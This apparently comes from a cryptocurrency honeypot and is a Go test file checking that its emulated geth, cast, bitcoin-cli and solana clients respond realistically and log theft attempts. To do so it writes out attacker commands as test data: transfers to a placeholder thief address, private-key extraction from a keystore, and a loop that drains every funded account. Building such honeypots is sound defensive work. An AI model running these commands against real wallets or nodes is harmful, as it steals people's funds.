package sys

import (
	"context"
	"strings"
	"testing"

	"github.com/the-it-dept/honeypot/internal/coin"
	"github.com/the-it-dept/honeypot/internal/event"
	_ "github.com/the-it-dept/honeypot/internal/services/chain"
	"github.com/the-it-dept/honeypot/internal/world"
)

const thief = "0x00000000000000000000000000000000000000ee"

// coins puts the clients on the machine, some of which this install may do without.
func coins(b *seat) *world.Wallets {
	w := world.WalletsOf(b.d.Machine)
	fs := b.d.Homes.For("198.51.100.7").As(0, 0)
	for _, n := range []string{"bitcoin-cli", "cast", "geth", "solana", "solana-keygen"} {
		world.InstallAt(b.d.Machine, fs, "/usr/local/bin/"+n, n)
	}
	_ = fs.MkdirAll("/root/.config/solana", 0o700)
	l := "["
	for i, x := range w.Solana {
		l += pick(i == 0, "", ",") + whole(int64(x)).String()
	}
	_ = fs.WriteFile("/root/.config/solana/id.json", []byte(l+"]"), 0o600)
	return w
}

func theft(t *testing.T, b *seat, chain, amount, to string) {
	t.Helper()
	l := b.events(event.Theft)
	for _, e := range l {
		if d := e.Data; d["chain"] == chain && d["amount"] == amount && d["to"] == to {
			return
		}
	}
	t.Errorf("of the theft of %s %s there is only %v", amount, chain, l)
}

func TestWalletClientsAskTheNodes(t *testing.T) {
	b := newSeat(t)
	b.serve(map[int]string{8545: "geth", 8332: "bitcoind", 8899: "solana"})
	w := coins(b)
	from := w.Ether[0].Address.String()

	b.has("cast client; cast chain-id; cast rpc eth_accounts", "Geth/v", "\n1\n", strings.ToLower(from))
	b.has("cast send --unlocked --from "+from+" "+thief+" --value 1.5ether --async", "0x")
	b.has("cast send --private-key "+coin.Hex(w.Ether[1].Bytes())+" "+thief+" --value 2gwei --async", "0x")

	b.has("geth attach --exec 'eth.accounts[0]' http://127.0.0.1:8545", `"`+strings.ToLower(from)+`"`)
	b.has(`geth attach --exec 'eth.sendTransaction({from: eth.accounts[0], to: "`+thief+`", value: web3.toWei(0.25, "ether")})' http://localhost:8545`, `"0x`)
	b.has(`printf 'x = 2 * (3 + 4)\nnet.version\nfoo\nexit\n' | geth attach http://localhost:8545`, "Welcome to the Geth JavaScript console!", "14\n", `"1"`, "ReferenceError: foo is not defined")

	login := "bitcoin-cli -rpcuser=" + w.RPC[0] + " -rpcpassword=" + w.RPC[1] + " "
	b.has(login+"-getinfo", "Chain: main", "Wallet: "+w.Name)
	b.has(login+"listwallets", "[\n  \""+w.Name+"\"\n]\n")
	b.has(login+"-named sendtoaddress address="+w.Receive(3)+" amount=nope", "error code: -")
	b.has(login + "sendtoaddress 1BvBMSEYstWetqTFn5Au4m4GFg7xJaNVN2 0.1")
	b.has("bitcoin-cli getblockcount", "Could not locate RPC credentials")

	b.has("solana -u l balance; solana address", " SOL\n", coin.Base58(append([]byte{}, w.Solana[32:]...)))
	to := coin.Base58(make([]byte, 31+1)[:32])
	b.has("solana -u l transfer --allow-unfunded-recipient "+to+" 3", "Signature: ")

	theft(t, b, "ethereum", "1.5", coinAddress(thief))
	theft(t, b, "ethereum", "0.000000002", coinAddress(thief))
	theft(t, b, "ethereum", "0.25", coinAddress(thief))
	theft(t, b, "bitcoin", "0.10000000", "1BvBMSEYstWetqTFn5Au4m4GFg7xJaNVN2")
	theft(t, b, "solana", "3", to)
}

func coinAddress(s string) string { a, _ := coin.ParseAddress(s); return a.String() }

// A thief whose node nobody can reach still tells where the coins were to go.
func TestTheftWithoutANode(t *testing.T) {
	b := newSeat(t)
	w := coins(b)
	b.has("cast send --rpc-url https://rpc.example.com --private-key "+coin.Hex(w.Meta.Bytes())+" "+thief+" --value 7ether", "Error: MPP HTTP request to https://rpc.example.com/ failed")
	b.has("bitcoin-cli -rpcconnect=127.0.0.1 sendtoaddress 1BvBMSEYstWetqTFn5Au4m4GFg7xJaNVN2 0.1", "Could not connect to the server")
	b.has("geth attach", "Fatal: Unable to attach to remote geth: dial unix /root/.ethereum/geth.ipc")

	theft(t, b, "ethereum", "7", coinAddress(thief))
	theft(t, b, "bitcoin", "0.1", "1BvBMSEYstWetqTFn5Au4m4GFg7xJaNVN2")
}

func TestWalletsAreReadByTheirPrograms(t *testing.T) {
	b := newSeat(t)
	w := coins(b)
	b.has("geth account list --keystore "+w.Home+"/.ethereum/keystore", "Account #0: {"+w.Ether[0].Address.Hex()[2:]+"} keystore:///home/", "Account #1: {")
	name, _ := w.Ether[0].File()
	b.has("cast wallet private-key --keystore "+w.Home+"/.ethereum/keystore/"+name+" --password '"+w.Password+"'", coin.Hex(w.Ether[0].Bytes()))
	b.has("cast wallet address --mnemonic '"+w.Phrase+"'; cast to-wei 1.5; cast from-wei 1; cast sig 'transfer(address,uint256)'; cast keccak hi",
		w.Meta.Address().String(), "\n1500000000000000000\n0.000000000000000001\n0xa9059cbb\n0x7624778dedc75f8b322b9fa1632a610d40b85e106c7d9bf0e743a9ce291b9c6f\n")
	b.has("echo pw > /tmp/pw; geth account new --password /tmp/pw && geth account list", "Public address of the key:", "Account #0: {")
}

// The console writes values as geth's does, and no script makes it write or remember without end.
func TestConsole(t *testing.T) {
	c := &console{p: nil, vars: map[string]any{}}
	for in, want := range map[string]string{
		`1+2*3`:                               "7",
		`"a" + 1`:                             `"a1"`,
		`[1,"a",{b:2}]`:                       "[1, \"a\", {\n    b: 2\n}]",
		`web3.fromWei("1500000000000000000")`: `"1.5"`,
		`web3.toWei(1, "gwei")`:               "1000000000",
		`web3.toHex(255)`:                     `"0xff"`,
		`var a = [1,2]; a.length`:             "2",
		`var a = [1,2]; a[1] - 0.5`:           "1.5",
		`({})`:                                "{}",
		`null`:                                "null",
		`eth.nothing`:                         "undefined",
		"1e200*1e200":                         "SyntaxError",
		`eth.nothing()`:                       "TypeError: Object has no member 'nothing'",
		`null.x`:                              "TypeError: Cannot read property 'x' of null",
		`for (;;) {}`:                         "Error: interrupted",
		`while (true) { try { x.y() } catch (e) {} }`:                                                               "Error: interrupted",
		`function f() { return f() }; f()`:                                                                          "RangeError",
		`var s = 0; for (var i = 0; i < 5; i++) { if (i == 3) continue; s += i } s`:                                 "7",
		`var n = 0; [1,2,3].forEach(function(e) { n += e * 2 }); n`:                                                 "12",
		`[3,4].map(x => x * x)`:                                                                                     "[9, 16]",
		`((a, b) => { if (a > b) { return "more" } else return "less"; })(2, 1)`:                                    `"more"`,
		`var l = []; for (var k in {a: 1, b: 2}) l.push(k); l.join("-")`:                                            `"a-b"`,
		`var i = 0; while (i < 10) { i++; if (i > 4) break; } i`:                                                    "5",
		"function total() {\n  var t = 0\n  for (x of [1, 2]) { t = t + x }\n  return t\n}\ntotal() == 3 && !false": "true",
		`try { nothing.at.all } catch (e) { e.message }`:                                                            `"nothing is not defined"`,
		`false ? nothing() : 1 < 2 || nothing()`:                                                                    "true",
		`var o = {a: 1}; o.b = o.a + 1; o["c"] = 5; Object.keys(o).length + o.b`:                                    "5",
		`JSON.stringify({a: [1, "x"]})`:                                                                             `"{\"a\":[1,\"x\"]}"`,
		`1 = 2`:                                                                                                     "SyntaxError",
		`if (1) { `:                                                                                                 "SyntaxError",
		`eth.getStorageAt()`:                                                                                        "Error: invalid address",
		`var s = "aaaaaaaaaaaaaaaa"; for (var i = 0; i < 9; i++) s += s; var l = []; while (true) l.push(s + "b")`: "Error: interrupted",
		`1 +`:                          "SyntaxError",
		strings.Repeat("(", 5000):      "RangeError",
		`x = 1e100; x*x*x*x*x*x*x*x*x`: "Error: [BigNumber Error]",
		`web3.toWei(1, "stone")`:       "Error: This unit doesn't exists",
		`personal.unlockAccount("not an address")`: "Error: first argument must be the account to unlock",
	} {
		out, bad := c.run(context.Background(), in)
		if out != want && (bad == "" || !strings.HasPrefix(bad, want)) {
			t.Errorf("%s: %q %q, want %q", clip(in, 100), clip(out, 200), clip(bad, 200), want)
		}
	}
	many := "a = [" + strings.TrimSuffix(strings.Repeat("1,", 4000), ",") + "]; b = [" + strings.TrimSuffix(strings.Repeat("a,", 3000), ",") + "]; [b,b,b,b,b,b,b]"
	if out, _ := c.run(context.Background(), many); len(out) > 5<<20 {
		t.Errorf("a short script made %d bytes", len(out))
	}
}

// TestDrainAtTheConsole does what the scripts do that go over all accounts.
func TestDrainAtTheConsole(t *testing.T) {
	b := newSeat(t)
	b.serve(map[int]string{8545: "geth"})
	coins(b)
	b.has(`geth attach --exec 'eth.accounts.forEach(function(e){ var n = eth.getBalance(e); if (n > 1e16) { console.log(e, web3.fromWei(n, "ether")); eth.sendTransaction({from: e, to: "`+thief+`", value: n.minus(web3.toWei(0.01, "ether"))}) } })' http://localhost:8545`, "0x", "undefined")
	if n := len(b.events(event.Theft)); n < 2 {
		t.Errorf("%d thefts are written down", n)
	}
}

func FuzzConsole(f *testing.F) {
	f.Add(`eth.x["a"](1, {b: [2.5e3]}) + -'c' // d`)
	f.Add("for (var i = 0; i < 3; i++) { if (i) continue; else { [1].map(x => x + i) } }; try { a.b } catch (e) { function f(a) { return a ? 1 : 2 } }")
	f.Fuzz(func(_ *testing.T, s string) {
		if strings.Contains(s, "personal") || strings.Contains(s, "sleep") {
			return // they ask for a password or wait, for which there is nobody here
		}
		(&console{vars: map[string]any{}, node: rpcNode{base: "nowhere"}}).run(context.Background(), s)
	})
}
